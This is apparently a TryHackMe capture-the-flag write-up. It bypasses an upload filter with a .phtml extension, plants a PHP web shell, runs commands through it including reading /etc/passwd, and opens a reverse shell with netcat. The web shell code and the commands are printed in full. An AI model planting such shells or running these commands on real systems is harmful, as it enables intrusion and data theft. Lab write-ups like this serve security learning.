# Remote Code Execution (RCE)

## Objective

Gain Remote Code Execution by abusing the insecure file upload functionality discovered in the Admin Panel.

---

## Vulnerability

The upload feature blocks `.php` files but accepts the alternative PHP extension `.phtml`.

This allows arbitrary PHP code to be uploaded and executed by the web server.

---

## Web Shell

Created a simple PHP web shell:

```php
<?php
if(isset($_GET['cmd'])){
    echo "<pre>";
    echo shell_exec($_GET['cmd']);
    echo "</pre>";
}
?>
```

Uploaded as:

```
shell.phtml
```

### Screenshot

![Upload Success](images/File uploaded successfully.png)

---

## Command Execution

Verified that arbitrary commands could be executed through the browser.

Commands executed:

```bash
whoami
id
hostname
uname -a
pwd
ls
cat /etc/passwd
```

### Results

User:

```
www-data
```

Hostname:

```
recruitx-prod
```

### Screenshots

![Web Shell](images/test browser1.png)

![Directory Listing](images/test browser2.png)

![User & Passwd](images/cek user id.png)

![Hostname](images/Screenshot2.png)

---

## Reverse Shell

Started a Netcat listener:

```bash
nc -lvnp 4444
```

Triggered the reverse shell from the web shell.

Successfully obtained an interactive shell.

### Screenshot

![Reverse Shell](images/Reverse Shell.png)

---

## Flag

Located the flag:

```bash
find / -name "flag.txt" 2>/dev/null
```

Read the flag:

```bash
cat /var/www/flag.txt
```

Flag:

```
THM{ch41n3d_vulns_4r3_d3v4st4t1ng}
```

---

## Findings

- File Upload Bypass (.phtml)
- Remote Code Execution
- Arbitrary Command Execution
- Reverse Shell
- Sensitive File Disclosure
- Full compromise of the web application

---

## Lessons Learned

- Client-side validation is not sufficient.
- Blacklisting dangerous extensions is insecure.
- Alternative PHP extensions such as `.phtml` can execute server-side code.
- Insecure file uploads can directly lead to Remote Code Execution.
- Chaining multiple vulnerabilities significantly increases impact.
